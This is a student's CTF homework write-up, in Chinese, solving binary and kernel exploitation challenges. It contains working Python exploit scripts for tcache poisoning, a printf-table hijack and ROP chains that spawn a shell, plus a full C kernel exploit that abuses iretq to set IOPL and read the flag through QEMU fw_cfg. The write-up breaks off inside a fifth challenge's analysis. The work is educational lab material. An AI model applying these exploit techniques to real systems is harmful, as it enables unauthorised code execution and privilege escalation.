學號：415551013
姓名：呂安曦

# 1. slime machine revenge revenge
## 題目

**slime machine revenge revenge**

Cute slime
並附了 nc 連線和原始檔案 `dist/share/slime_machine.c`
## 分析
![[HW3-3_checksec.png|441]]
-> 有開 PIE -> 程式每次執行會隨機挑一個基底位址載入（ASLR）
##### 程式碼
系統有五個主要功能：`create`、`delete`、`get information`、`set information`、`gift`
1. **create**：創建一隻史萊姆，並 `malloc` 一個空間給他
   ```c
   void create() {
	    if (idx >= 0x100)  return; 
	    int size; 
	    printf("size: "); scanf("%d", &size);
	    
	    if(size > 0x90) puts("Too large");
	    else{
	        slime_size[idx] = size;
	        slime_ptrs[idx] = malloc(size);
	        slime_status[idx] = 1;
	        
	        printf("Create!!! SLIME[%d]\n", idx);
	        idx++;
	    }
	}
   ```
   - 史萊姆數量上限為 100 隻
   - 每個史萊姆大小 $\leq$ 0x90
1. **delete**：正常的刪除史萊姆並 `free` 掉分配給他的空間
2. **get information**：獲得指定 idx 的史萊姆資訊
   ```c
   void get(){
	    int idx;
	    printf("index: "); scanf("%d", &idx);
	    if(idx < 0 || idx > 0x100){
	        printf("error index\n");
	        return;
	    }
	    printf("SLIME[%d]: %s\n", idx, slime_ptrs[idx]);
	}
   ```
   沒有檢查史萊姆是否存在 --> 可以讀取已經刪除的史萊姆資訊
3. **set information**：修改指定 idx 的史萊姆資訊為任意內容
   ```c
   void set() {
	    int idx;
	    printf("index: "); scanf("%d", &idx);
	    if(idx < 0 || idx > 0x100){
	        printf("error index\n");
	        return;
	    }
	    printf("data: ");
	    read(0, slime_ptrs[idx], slime_size[idx]); 
	}
   ```
   沒有檢查史萊姆是否存在 --> 可以修改已經刪除的史萊姆資訊
      >[!abstract] read()
   >`read(int fd, void *buf, size_t count)`
   >- `read(0, ptr, size)`：從標準輸入（stdin，`fd` 0）最多讀取 `size` 個位元組，直接寫入 `ptr` 指向的記憶體位址
4. **gift**
   ```c
   int LD_GIFT(struct dl_phdr_info *info, size_t size, void *data) {
	    if (strstr(info->dlpi_name, "/lib64/ld-linux-x86-64.so.2") != NULL) 
	        printf("gift: %p\n", (void *)info->dlpi_addr);
	    return 0;
	}
	
	if (dl_iterate_phdr(LD_GIFT, NULL) == -1) {
		perror("dl_iterate_phdr failed");
		return EXIT_FAILURE;
	}
   ```
   `dl_iterate_phdr()`：遍歷程式載入的 ELF 物件（例如執行檔、共享函式庫），並呼叫 `LD_GIFT()`，由 `LD_GIFT()` 印出 Linux 動態連結器（ld-linux）的 base address

## 解題
##### 流程
1. **獲得 ld base**：從 `LD_GIFT()` 獲得 ld  base address
2. **洩漏 PIE**：
	1. `ld_base + LD_R_DEBUG` 算出 `_r_debug` 位址，對 `+0x8`（`r_map` 欄位） tcache poisoning，拿到 `r_map` 指標
	   >[!abstract] `_r_debug`
	   >ld.so（動態連結器）內部維護的除錯用結構，包含目前載入的共享函式庫及所在位址資訊
	   >```c
	   >struct r_debug {	    
	   >	int r_version;              // +0x0	    
	   >	struct link_map *r_map;     // +0x8  
	   >	...
	};
	   >```
	   >`link_map` 是一條鏈結串列，每個節點代表一個被載入的模組，例如：
	   >```text
	   >r_map ──► [link_map: chal] ──► [link_map: libc]  ─ ... ─► NULL
	   > 		   l_addr = ?           l_addr = ?
	   > 		   l_name = "..."       l_name = "..."            
	   > 		   l_next ──┘           l_next = NULL
	   >```
	   >通常第一個節點是主執行檔
	   
	2. 主執行檔載入完後，ld.so 會把「PIE 實際載入的位址」記錄在主執行檔的  `l_addr` 
	   -> 對 `r_map` tcache poisoning，讀出 `link_map` 開頭（`l_addr` 欄位）
1. **【沒有用到】洩漏 libc**：
   從 ld.so 的 `_rtld_global` 結構找 libc 的 `link_map`，poisoning 讀出它的 `l_addr`，拿到 libc base。
   
2. **洩漏 stack**：
	1. 對 `slime_ptrs` 陣列 (`pie + SLIME_PTRS`)  poisoning，把 `slime_ptrs[0]` 覆蓋為「ld.so 內部的 `__libc_stack_end`」位址
	   >`__libc_stack_end`：用來記錄程式啟動時主執行緒 stack 頂端邊界
	   
	2. 用 `get(0)` 印出 stack 頂端的位址
3. **組 return address**：
   - 用`pie + WIN` 算出 `win()` 函式的實際位址，並從執行檔檢查 binary 的結果得出 `WIN_RET` = `WIN` + 0x19 
   - 用 `stack_end` + `MAIN_SAVED_RIP` 算出 `main()` 的 return address 並 poisoning，
   - 對齊填充、`WIN_RET` 和 `win` 位址，讓程式返回時跳進 `win()`
1. 結束 `main()`，跳進 `win()` 執行 `system("/bin/sh")`，拿到 shell 


##### 實作
1. offset 和位址用 Docker 內跑 `get_addr.py` 得出
   ```python
   LD_RTLD_GLOBAL = 0x3a040 
	LD_R_DEBUG = 0x3b118
	LD_STACK_END = 0x39a90
	LIBC_SYSTEM = 0x50d00
	LIBC_ENVIRON = 0x222200
	WIN = 0x1681
	PIE_DYNAMIC = 0x3d68
	SLIME_PTRS = 0x4040
	MAIN_SAVED_RIP = -0x108
	STACK_END_ENVIRON = -0x18
   ```
2. `poison_to()`：Tcache poisoning
   下一次大小為 size 的配置落在 target 位址，並回傳該配置的 slime index
   ```python
   def poison_to(target, size):
	    global heapbase, heap_offset
	    d_chunk = max(size + 0x10, 0x20)  # 相鄰 chunk 的距離 (0x10: header)
	
	    # tcache: B → A
	    a = create(size)
	    b = create(size)
	    delete(a)
	    delete(b)
	
	    fd_a = u64(get(a)[:8].ljust(8, b"\0"))      # 補 \0 補到 8 bytes
	    fd_b_data = get(b)
	    fd_b = u64(fd_b_data[:8].ljust(8, b"\0"))
	    if heapbase is None:
	        heapbase = fd_a << 12                           # safe-linking
	        mask = (1 << (8 * min(len(fd_b_data), 8))) - 1  # 取前面的部分
	        
	        # 測試 A 在這個 heap page 的位移
	        for move in range(0, 0x1000, 0x10):
	            candidate = heapbase + move
	            if ((candidate ^ ((candidate + d_chunk) >> 12)) & mask) \
		            == (fd_b & mask):
	                heap_offset = move
	                break
	        else:
	            raise RuntimeError("cannot initialize heap offset")
	
	    chunk_a = heapbase + heap_offset
	    chunk_b = chunk_a + d_chunk
	    heap_offset += 2 * d_chunk  # chunk_a + chunk_b
	
	    # 偽造的 fd 值，依「存放位置」重新 safe-linking 
	    dec_target = (target & ~0xf) ^ (chunk_b >> 12)
	    set_info(b, p64(dec_target), size)
	    create(size)                            # 取 b 
	    return create(size)                     # dec_target 位址對應的 chunk
   ```
   - `mask`：只比較低 32 bits、忽略補出的高位零，避免排除正確的 safe-linking 位址候選
     舉例：
     ```
	記憶體：      [A] [B] [C] [D] [\0] [X] [Y] [Z]
	get() 回傳：  [A] [B] [C] [D]
	補成 8 bytes：[A] [B] [C] [D] [0] [0] [0] [0]
	.-----------.------------------------------------------------
	目的為比較：   [A] [B] [C] [D] [忽略] [忽略] [忽略] [忽略]
     ```
1. 獲得 ld base
   ```python
	r.sendlineafter(b'>>> ',b'5')
	r.recvuntil(b"gift: ")
	ld_base = int(r.recvline(),16)
	print("ld: ", ld_base)
   ```
2. 洩漏 PIE
   ```python
   # ========= Leak loader and PIE =========
	r_debug = ld_base + LD_R_DEBUG #  _r_debug
	r_map = u64(get(poison_to(r_debug + 8, 0x30))[:8].ljust(8, b"\0"))
	
	dec_idx = poison_to(r_map, 8)
	for byte in range(1, 4):
	    set_info(dec_idx, b"\x01" * byte, byte)
	    data = get(dec_idx)
	    if len(data) >= 6:
	        pie = u64(data[:8].ljust(8, b"\0")) & ~((1 << (8 * byte)) - 1)
	        set_info(dec_idx, b"\0" * byte, byte)  # 恢復 r_map 原本的 PIE 位址
	        break
	else:
	    raise RuntimeError("PIE leak was truncated")
	print("PIE: ", pie)
   ```
3. 洩漏 stack
   ```python
   # ========= Leak stack and overwrite saved RIP =========
	dec_idx = poison_to(pie + SLIME_PTRS, 0x30)
	set_info(dec_idx, p64(ld_base + LD_STACK_END), 0x30)
	stack_end = u64(get(0)[:8].ljust(8, b"\0"))
	print("stack_end: ", stack_end)
   ```
4. 組 return address
   ```python
   win = pie + WIN
	WIN_RET = WIN + 0x19    # 執行檔檢查 binary 的結果
	retaddr = stack_end + MAIN_SAVED_RIP
	dec_idx = poison_to(retaddr, 0x30)
	set_info(dec_idx, b"A" * (retaddr & 0xf) + p64(pie + WIN_RET) + p64(win), 0x30)
	print("ret target: ", retaddr)
	
	r.sendlineafter(b'>>> ', b'6')
	r.interactive()
   ```
1. 取得 flag
   ![[HW3-3_flag.png]]
   flag = `CTF{slime_not_a_bad_slime@when_dont_need_to_do_heap_exploit:(}`


# 2. 特別的愛給特別的你
## 題目

**特別的愛給特別的你**

special love for special you
並附了 nc 連線和原始檔案 `dist/share/chal.c`
## 分析
checksec
![[HW3-4_checksec.png|359]]
Full RELRO → GOT 唯讀，不能覆寫 GOT

##### 程式碼
```c
void win(){
    system("/bin/sh");
}

__attribute__((constructor)) void init_program(){
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stdin, NULL, _IONBF, 0);
    int lol = 67;
    puts("Special gifts for a special you:");
    printf("init_program: %p\n", init_program);
    printf("puts: %p\n", puts);
    printf("lol: %p\n", &lol);
}

int main(){
    puts("An special arbitrary write for a special you!!!");
    uint64_t *target = 0;
    uint64_t value = 0;
    scanf("%p %zx", &target, &value);
    *target = value;
    printf("write %lx -> %p\n", value, target);
    _exit(0);
}
```
- `init_program` 洩漏
	- init_program 自己的位址 -> 可以推出 PIE base
	- puts 的位址 -> 可以推出 libc base
	- 區域變數 lol 的位址 -> 可以推出 stack 位址、main() 在 stack 上的固定偏移

- `main()`
  讀進一個位址（target）跟一個數值（value），並 `*target = value`
  --> 任意寫入


## 解題
##### 流程
1. 查找 offset 的值
2. 第一次任意寫入：改 printf 的函式表，讓 `%x` 指向 stack 上存有 `main` 位址的位置
   >`printf` 處理 `%lx` 時，glibc 會查 `x` 並呼叫裡面的指標
   >-> 讀出的指標是 main -> 再次進入 main
   
   選在 `printf_function_table` / `printf_arginfo_table` 這兩個相鄰的 libc 全域變數交界，錯開 7 bytes，讓一次 8-byte 寫入從 `P+7` 開始，同時讓目標指標對齊在 `P+8`
3. 第二次任意寫入：把 `win()` 的位址寫進二進位一塊可控、可讀寫的記憶體
4. 第三次任意寫入：讓 `%x` 指向剛剛的記憶體（讓 `%x` 改為呼叫 `win`）
   `printf` 處理 `%lx` 時，glibc 查出 `win()`
5. 獲得 bin/sh

##### 實作
1. 在本地查找 offset 的值
	```bash
	readelf -sW chal | grep -E ' (init_program|win|main)$'
	readelf -sW /lib/x86_64-linux-gnu/libc.so.6 | grep ' puts@@
	```
	![[HW3-4_offsets.png]]
	- init = 0x1213
	- win = 0x11f9
	- puts = 0x8db60
	
	![[HW3-4_writable.png]]
	- writable = 0x4000
	
	![[HW3-4_printf_table.png|323]]
	- printf_table = 0x212700
	
	![[HW3-4_leak_stack.png|243]]
	![[HW3-4_ret_slot.png|650]]
	- ret_offset = 0x6c

2. 第一次任意寫入
   ```python
   printf_func_table = libcbase + p_table_offset

	r.sendlineafter(
	    b"An special arbitrary write for a special you!!!\n", 
	    # 讓一次 8-byte 寫同時達成「把 1 寫到 printf_func_table+7」
	    hex(printf_func_table + 0x7).encode() + b" " 
	    + hex((1 | ((main_addr - (ord('x') * 8))) << 8)).encode()
	)
   ```

3. 第二次任意寫入
   ```python
   writable = piebase + writable_offset
	win_addr = piebase + win_offset
	
	r.sendlineafter(
	    b"An special arbitrary write for a special you!!!\n", 
	    hex(writable).encode() + b" " + hex(win_addr).encode()
	)
   ```
4. 第三次任意寫入
   ```python
   r.sendlineafter(
	    b"An special arbitrary write for a special you!!!\n", 
	    hex(printf_func_table + 0x7).encode() 
	    + b" " + hex((1 | ((writable - (ord('x') * 8))) << 8)).encode()
	)
   ```
5. 獲得 flag
	![[HW3-4_flag.png|492]]
	flag = `CTF{This_Is_a_SpeCia1_LLOVE_FOR_y0U@Do_Y0u_L1k3_mY_lOv3???}`

# 3. SimpleNote SP0
## 題目

**SimpleNote SP0**

Never Stop Heap Grooming!!!
並附了 nc 連線和原始檔案 `dist/share/chal.c`
## 分析
##### 環境
  ![[HW3-5_chexksec.png|347]]
##### 程式碼：
`chal.c` 可以對 note 進行四個功能 `add`、`delete`、`edit`、`show` 和一個 gift
- gift 洩漏 stack 中的變數位址 -> 可以推得 `main` 的 saved RBP
- 其中`add_note` 中的 `get_size()` 限制筆記的大小上限為 0x100，但 `get_index()`
  ```C
	int get_index(){
		unsigned int index; scanf("%d", &index);
		if (index > sizeof(SIZE_ARRAY)){   // 應該用元素個數 8，卻用了 sizeof = 16
			puts("[x] Index out of the range");
			exit(0);
		}
		return index;
	}
  ```
   使用 `index > sizeof(SIZE_ARRAY)` 檢查範圍，`SIZE_ARRAY` 是 `unsigned short[8]`
	- 合法 index = 0~7
	- `sizeof(SIZE_ARRAY)` = 總 byte 數 = 16
	
	-> index 8~16 都能通過檢查 -> 可以<mark style="background: #FFF3A3A6;">越界存取</mark>！



- 檢查 `SIZE_ARRAY`
   ![[HW3-5_array.png]]
   中間隔 0x20 = 32 byte，`SIZE_ARRAY` 的型別是 unsigned short，每個元素佔 2 bytes
   --> padding 結束剛好是 `SIZE_ARRAY[15]`
	  ```
				   bss 記憶體（小到大）
		   ┌───────────────┬────────────────┬─────────────────────────
		   │   SIZE_ARRAY  │    padding     │        NOTE_ARRAY      
		   ├───┬───┬───┬───┼────────────┬───┼───┬─────────────────────
	index: │ 0 │ 1 │ … │ 7 │      …     │15 │16 │          …         
		   └───┴───┴───┴───┴────────────┴───┼───┴─────────────┬───────
		                                    │        0        │    …  
		    ────────────────────────────────┴─────────────────┴───────
	  ```
   -> 可以造成位址重疊
## 解題
##### 流程
1. `gift` 取得 saved RBP 位址
2. **位址重疊**：
   讓 `NOTE_ARRAY[0]` 的位址 = `SIZE_ARRAY[16]`的位址，   `add(16,0)` 佔據 `SIZE_ARRAY[16]` 的位置，再 `add(0, 0x100)` 建立 note0，`malloc()` 回傳的 heap 指標寫進 `NOTE_ARRAY[0]`
   -> `show(16)`/`edit(16)` 從只能動 0x100 bytes 變成能讀寫一大片 heap
2.  **獲得 libc base address**
	1. 配置 9 個 chunk、釋放前 8 個：前 7 個進 tcache，第 8 個進 unsorted bin。
	   進 unsorted bin 的 chunk 會被 glibc 自動寫入 libc 內部位址
	2. 用 `show(16)` 讀取 unsorted bin 的 fd/bk，取得 libc 位址並計算 libc base
3. Tcache poisoning 將 tcache 中的 next 指標透過 `edit(16)` 覆寫成 stack 上的 saved RBP
   >有開 canary check -> 不能寫到 main 的 return address
   
4. 寫入 ROP chain，讓 `main` 返回時執行 `system("/bin/sh")` 並取得 flag。

##### 實作
1. 取得 saved RBP 位址
	```python
	r.sendlineafter(b"Note > ", b"5")
	r.recvuntil(b"[!] gift: ")
	gift_addr = int(r.recvline().strip(), 16)
	saved_RBP = gift_addr + 0x10
	assert saved_RBP % 16 == 0
	```
2. 讓 `NOTE_ARRAY[0]` 的位址 = `SIZE_ARRAY[16]`的位址，讓`show(16)`/`edit(16)` 讀寫大範圍 heap
	```python
	add(16, 0)
	add(0, 0x100)
	```
3.  創造進入 unsorted bin 的 chunk
	```python
	# 前 7 個: tcache，第 8 個: unsorted bin
	for index in range(1, 9):
	    delete(index)
	
	# 第 8 個: unsorted bin
	leak = show()
	unsorted_fd = u64(leak[0x8a0:0x8a8])
	unsorted_bk = u64(leak[0x8a8:0x8b0])
	
	log.info(f"unsorted fd={unsorted_fd:#x}")
	log.info(f"unsorted bk={unsorted_bk:#x}")
	assert unsorted_fd == unsorted_bk
	```
1. 獲得 libc base address
	![[HW3-5_unsorted_offset.png]]
	unsorted fd offset = `0x21ace0`
	```python
	UNSORTED_FD_OFFSET = 0x21ace0
	libc_base = unsorted_fd - UNSORTED_FD_OFFSET
	libc = ELF("/usr/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
	libc.address = libc_base
	log.info(f"libc base={libc_base:#x}")
	```
2.  tcache 中的 next 指標透過 `edit(16)` 覆寫成 stack 上的 saved RBP
	>`malloc(0)` 的 chunk 到 index 0：  0x20（最小的 chunk 大小）
	>index 0 到 index 8：            8 × 0x110	（x86-64 glibc 的 chunk 大小：0x110）
	>--> 總偏移：                         0x20 + 8 × 0x110 = 0x8a0
	
	```python
	# 清空 tcache list
	for index in range(1, 8):
	    add(index, 0x100)
	
	add(8, 0x100)
	delete(8)       # tcache list: 8
	tcache_leak = u64(show()[0x8a0:0x8a8])   # chunk 8 next
	log.info(f"tcache_leak >> 12={tcache_leak:#x}")   # safe-linking
	
	# Tcache poisoning: tcache list：8 -> 1。
	add(8, 0x100)
	delete(1)
	delete(8)
	
	# chunk 8 的 tcache next 改成 saved_RBP
	encoded_next = p64(saved_RBP ^ tcache_leak)
	edit(16, b"A" * 0x8a0 + encoded_next)
	```
1. 建立 ROP chain： `system("/bin/sh")`
	```python
	libc_rop = ELF("/usr/lib/x86_64-linux-gnu/libc.so.6", checksec=False)
	rop = ROP(libc_rop)
	ret = libc_base + rop.find_gadget(["ret"]).address
	pop_rdi = libc_base + rop.find_gadget(["pop rdi", "ret"]).address
	system = libc.sym["system"]
	binsh = libc_base + next(libc_rop.search(b"/bin/sh\x00"))
	
	chain = flat(
	    0,          # fake saved RBP
	    ret,        # stack alignment
	    pop_rdi,
	    binsh,
	    system,
	)
	```
1. chunk 8 的 tcache next（saved_RBP 的位址）改放 ROP
	```python
	# saved_RBP 改 ROP
	add(8, 0x100)
	add(10, 0x100)
	edit(10, chain)
	```
2. 執行，獲得 flag
	![[HW3-5_flag.png]]
	flag = `CTF{I_th1nk_y0u_k20w_h0w_t0_l34k_1ibc_and_easy_t0_u3e_Us3_4fter_fr33_0verwrite_r3turn_address@btw_th1s_v3rsi0n_is_n3rf_v3ersion...s33_y0u_n3xt_time!!!???}`


# 4. 獨屬於你的魔法
## 題目

**獨屬於你的魔法**

找到獨屬於你的魔法吧
並附了 nc 連線和檔案
## 分析
檢查題目檔案，略過 `usertoken`/、`secret/`、`PoW/`、`CTFuser/`、`settings.py` 等驗證檔案
##### 資訊
從 `README.md`：
```md
This is a linux kernel challenge environment project for CTF. It can use to pack your kernel challenge which startup by qemu.

It support some functions, like Proof of Work(PoW)、verify CTFd token.
```
##### 系統流程
從 `src/app.py` 可以看出系統整體流程為：
1. 驗證：PoW、使用者
2. 接收 exploit （下載的檔案被命名為 `exploit`）放入虛擬機 
3. 啟動 QEMU 並將 exploit 提供給系統
   ```c
   subprocess.run(["./challenge/run.sh", output_path])
   ```

從 `src/challenge/run.sh`：
- 啟動虛擬機
   ```sh
	if [ -z "$1" ] ...
	else
		echo "Exploit supplied"
		# Exploit executable supplied as first argument
		qemu-system-x86_64 \
			...
			-cpu qemu64,+smap,+smep \
			-drive file=$1,format=raw,index=0,media=disk
   ``` 
   啟用 SMEP、SMAP
   如果第一個命令列參數不是空的，就啟動虛擬機並將指定檔案作為磁碟掛載

從 `src/challenge/initramfs.cpio/init`
```bash
cp /dev/sda /tmp/e
chmod +x /tmp/e

chmod 600 flag.txt

insmod /driver/wand.ko

setsid cttyhack setuidgid 1000 /bin/sh
```
1. 把 QEMU 啟動腳本掛載的磁碟內容複製到 `/tmp/e`，並賦予執行權限
2. 初始為 UID/GID 1000 的低權限身分，`flag.txt` 只有 root 可以讀取和修改
3. `insmod /driver/wand.ko` 把 `wand.ko` 載入 Linux Kernel
   --> 檢查 `/driver/wand.ko`

從 `src/challenge/initramfs.cpio/driver/wand.c`：
```c
struct iret_frame {
	__u64 rip;
	__u64 cs;
	__u64 rflags;
	__u64 rsp;
	__u64 ss;
};

#define WAND_CAST _IOW(WAND_MAGIC, 0, struct iret_frame)
```
- 定義 `WAND_CAST`，讓 User Space 能向 Kernel Space 傳入 `iret_frame` 結構
```c
static long wand_ioctl(struct file *f, unsigned int cmd, unsigned long uarg) {
	if (cmd != WAND_CAST) return -EINVAL;
	if (atomic_xchg(&spell_cast, 1)) return -EPERM;
	struct iret_frame fr;
	if (copy_from_user(&fr, (void __user *)uarg, sizeof(fr))) return -EFAULT;

	memset(magic_core, 0, sizeof(magic_core));
	*((__u64 *)(magic_core + OFF_RIP))    = fr.rip;
	*((__u64 *)(magic_core + OFF_CS))     = fr.cs;
	*((__u64 *)(magic_core + OFF_RFLAGS)) = fr.rflags;
	*((__u64 *)(magic_core + OFF_RSP))    = fr.rsp;
	*((__u64 *)(magic_core + OFF_SS))     = fr.ss;

	pr_alert("[wand] casting: rip=%llx cs=%llx rfl=%llx rsp=%llx ss=%llx\n",
		 fr.rip, fr.cs, fr.rflags, fr.rsp, fr.ss);

	void *pivot = magic_core;
	unsigned long tramp = swapgs_restore_addr;

	asm volatile(
		"mov %0, %%rsp\n\t"
		"jmp *%1\n\t"
		:: "r"(pivot), "r"(tramp) : "memory"
	);

	__builtin_unreachable();
}
```
1. 檢查使用者的請求是否合法：
	- `cmd != WAND_CAST` 拒絕不支援的指令
	- `atomic_xchg()` 限制整個模組只能接受一次有效指令嘗試
	- `copy_from_user()` 將 User Space 傳入的資料複製至 Kernel Space
2. 將 `iret_frame` 欄位寫入 Kernel 記憶體中的 `magic_core`，再把 Kernel stack 切換到 `magic_core`
   -> RSP ← magic_core
3. 跳到 `SWAPGS_RESTORE_ADDR`=`0xffffffff820015d0UL` 後，從 Kernel stack 取資料
   -> 從 `magic_core` 的 stack layout 取資料
4. iretq 使用 `magic_core + 128` 的 RIP/CS/RFLAGS/RSP/SS 並 return
   -> RIP/CS/RFLAGS/RSP/SS <mark style="background: #FFF3A3A6;">可以控制</mark>！
   > [!abstract] IOPL in RFLAGS
   > `in` 和 `out` 是 CPU 用來直接讀寫硬體 I/O port 的指令，一般使用者程式執行時，CPU 會檢查權限，若權限不足就無法執行。
   > `RFLAGS` 裡的 **IOPL 欄位控制使用者態能否執行 I/O 指令**
   > - `IOPL` = 0：一般使用者態不能直接使用 I/O port
   > - `IOPL` = 3：允許使用者態執行 `in`、`out`
   
   -> 可以把 RFLAGS 的 IOPL 設為 3 允許使用者輸入輸出
   -> 程式從 kernel 返回 user 態後能執行 `in`、`out` 指令，操作 QEMU `fw_cfg` 的 I/O port 讀出 initramfs，把它視為 `cpio` 封裝檔並從其中解析出 `flag.txt`
   > `fw_cfg`：QEMU 的虛擬裝置，可以讓客體 Linux 讀取 QEMU 預先放入的資料
   

## 解題
##### 流程
`exp.c`
1. 開啟 `wand.ko` 建立的 `/dev/wand`取得 file descriptor
2. 撰寫 exploit 函式 `win()`
	1. 設定 `fw_cfg` 的資料項目
	2. 從 `fw_cfg` 逐位元組讀取 initramfs
	3. 解析 cpio，尋找並輸出 `flag.txt`
3. 建立 user mode exploit，準備 `iret_frame`：
	- `RIP`：指向 `win()`
	- `RSP`：指定 user mode stack
	- `CS`：user mode 程式碼段
	- `SS`：user mode 堆疊段
	- `RFLAGS`：將 IOPL 設為 3
4. 將準備好的 `iret_frame` 傳給 `ioctl`，由 Kernel 寫入 `magic_core`，再將 `RSP` 切換到 `magic_core`
5. 跳到 `swapgs_restore_addr` 執行 `iretq`，程式會按照 exploit 設定的 `RIP`、`RSP` 和 `RFLAGS` 返回 user mode 執行 `win()` 
6. 系統把 QEMU 啟動腳本掛載的磁碟內容複製到 `/tmp/e`，並賦予執行權限 
   -> shell 輸入`/tmp/e` 執行腳本

##### 實作
1. 寫 exploit 函式 `win()`
   透過 QEMU 的 `fw_cfg` 介面讀取 initrd （初始 RAM 磁碟）資料
	```c
	static void win(void) {
	
	    // fw_cfg read u32
	    uint32_t initrd_size = 0;
	    asm volatile("outw %w0, %w1" :: "a"(FW_CFG_INITRD_SIZE), 
		    "Nd"(FW_CFG_SEL)); // outw
		    
	    // inb_p：每次讀取 1 Byte，共讀取 4 Bytes，組成 initrd_size
	    for (int i = 0; i < 4; i++)
	        ((uint8_t *)&initrd_size)[i] = inb_p(FW_CFG_DATA);
		
		// 根據取得的 initrd_size 配置足夠的記憶體
	    uint8_t *archive = malloc(initrd_size);
	    if (!archive) {
	        perror("malloc");
	        exit(1);
	    }
	
	    // 讀取完整的 initrd 資料
	    asm volatile("outw %w0, %w1" :: "a"(FW_CFG_INITRD_DATA), "Nd"(FW_CFG_SEL));
	    for (uint32_t i = 0; i < initrd_size; i++)
	        archive[i] = inb_p(FW_CFG_DATA);
	
	    print_flag(archive, initrd_size);
	    free(archive);
	    exit(0);
	}
	```
1. 寫完整的 `exp.c`
	```c
	struct iret_frame {
	    uint64_t rip, cs, rflags, rsp, ss;
	};
	
	#define WAND_CAST _IOW('a', 0, struct iret_frame)   // ioctl 指令編號，用於 User Space 向 Kernel Space 傳資料
	
	#define FW_CFG_SEL  0x510           // Selector Port，用於選擇要存取的資料項目
	#define FW_CFG_DATA 0x511           // Data Port，用於讀取所選項目的資料
	#define FW_CFG_INITRD_SIZE 0x000b   // initrd 大小的項目編號
	#define FW_CFG_INITRD_DATA 0x0012   // initrd 原始內容的項目編號
	
	/*用 x86 的 inb 指令，從指定的 I/O Port（輸入／輸出埠）讀取 1 Byte 的資料*/
	static inline uint8_t inb_p(uint16_t port) {
	    uint8_t value;
	    asm volatile("inb %w1, %b0" : "=a"(value) : "Nd"(port));
	    return value;
	}
	...
	
	#define USER_STACK_SIZE (32 * 4096)     // 32 個 4 KB page
	static uint8_t user_stack[USER_STACK_SIZE] __attribute__((aligned(16)));
	
	int main(void) {
	    int fd = open("/dev/wand", O_RDWR);
	    if (fd < 0) {
	        perror("open /dev/wand");
	        return 1;
	    }
		
		// 讀取並保存目前 CPU 的 CS、SS 和 RFLAGS 暫存器內容
	    uint64_t cs, ss, rflags;
	    asm volatile("mov %%cs, %0" : "=r"(cs));
	    asm volatile("mov %%ss, %0" : "=r"(ss));
	    asm volatile("pushfq; pop %0" : "=r"(rflags));
	
	    rflags |= 0x200;       /* IF */
	    rflags |= 0x3000;      /* IOPL = 3 */
	    rflags &= ~(1ULL << 10); /* clear DF */
	
	    uint64_t stack_pointer = (uint64_t)(user_stack + USER_STACK_SIZE);
	    stack_pointer &= ~0xfULL;
	    stack_pointer -= 8;
	
	    struct iret_frame frame = {
	        .rip = (uint64_t)win,
	        .cs = cs,
	        .rflags = rflags,
	        .rsp = stack_pointer,
	        .ss = ss,
	    };
	    
	    if (ioctl(fd, WAND_CAST, &frame) < 0) perror("ioctl");
	    return 1;
	}
	```
	
	**其中的組合語言說明：**
	- %0：第一個輸出運算元
	- "=r"：指定輸出使用通用暫存器
	- `mov %%cs, %0`：將 `CS` 的內容存入變數 `cs`。
	- `pushfq`：將內容 push 進 Stack
	- `pop %0`：將 Stack 頂端的資料取出存入變數
1. 在 Linux x86-64 環境中編譯 `exp.c`
	```bash
	gcc -static -O2 exp.c -o exp
	```
2. 將 `exp.c` 轉為可外部存取的 URL
	1. 提供 exploit 的網址
		進入 `exp.c` 檔案在的資料夾
		```bash
		python3 -m http.server 8000
		```
	2. 【可選】安裝 cloudfare
		```powershell
		winget install --id Cloudflare.cloudflared -e
		```
		
		重新開啟 PowerShell
	1. 產生 URL
		```powershell
		cloudflared tunnel --url http://localhost:8000
		```
		![[HW3-6_link.png]]
		URL = `https://<遮住的內容>.trycloudflare.com/exp`
		> 需要等一下才能連

1. 進入 `exp` 所在資料夾，nc 連線到題目
	```bash
	================================
	[!] solver/solve_pow.py <prefix> can caculate answer!
	[+] Prefix: oURBW7NIGym9CouQ
	[!] Your Answer :
	```
	
	Your Answer: 填入另外用 `python3 solve_pow.py <prefix>` 算出來的答案，輸入 `y` 確定上傳資料
1. 輸入  `https://<遮住的內容>.trycloudflare.com/exp` 進入 shell
2. 輸入 `/tmp/e` 拿到 flag
![[HW3-6_flag.png]]
3. flag = `CTF{The_true_magic_is_in_the_journey_of_finding_it@I_believe_you_found_your_own_magic_on_your_own!!!}`
# 5. 魔法少女まどか☆マギカ
## 題目

**魔法少女まどか☆マギカ**

僕と契約して、魔法少女になってよ！
並附了 nc 連線、qb.ko、QEMU 環境

## 分析
檢查題目檔案，略過 `usertoken`/、`secret/`、`PoW/`、`CTFuser/`、`settings.py` 等驗證檔案
##### 系統流程
從 `src/app.py` 可以看出系統整體流程為：
1. 驗證：PoW、使用者
2. 接收 exploit （下載的檔案被命名為 `exploit`）放入虛擬機 
3. 啟動 QEMU 並將 exploit 提供給系統
   ```c
   subprocess.run(["./challenge/run.sh", output_path])
   ```

從 `src/challenge/run.sh`發現有啟用 SMEP、SMAP，如果第一個命令列參數不是空的，就啟動虛擬機並將指定檔案作為磁碟掛載

從 `src/challenge/initramfs.cpio/init`
```bash
cp /dev/sda /tmp/e
chmod +x /tmp/e

chmod 600 flag.txt
insmod /driver/qb.ko
setsid cttyhack setuidgid 1000 /bin/sh
...
```
1. 把 QEMU 啟動腳本掛載的磁碟內容複製到 `/tmp/e`，並賦予執行權限
2. `flag.txt` 只有 root 可以讀取和修改
3. `insmod /driver/qb.ko` 把 `qb.ko` 載入 Linux Kernel
   --> 檢查看起來很邪惡的 `qb.c`
4. 切換至 UID/GID 為 1000 的低權限身分啟動 Shell

從 `src/challenge/qb.c`
```c
static long qb_ioctl(struct file *file, unsigned int cmd, unsigned long arg) {
    long ret;
    mutex_lock(&LOCK);

    switch (cmd) {
        case CONTRACT_SIGN: {
            struct contract contract_arg;
            if (copy_from_user(&contract_arg, 
	            (void *)arg, sizeof(contract_arg)) != 0) {
                return -1;
            }

            ret = contract_sign(contract_arg);
            break;
        }
        case PURE_SOUL_GEM: {
            struct pure_size pure_arg;
            if (copy_from_user(&pure_arg, (void *)arg, sizeof(pure_arg)) != 0) 
                return -1;

            ret = pure_soul_gem(pure_arg);
            break;
        }
        case ATTACK: {
            struct attack_t attack_arg;
            if (copy_from_user(&attack_arg, 
	            (void *)arg, sizeof(attack_arg)) != 0) {
                return -1;
            }
            ret = attack_witch(attack_arg);
            break;
        }
        default:
            ret = -1;
            break;
    }

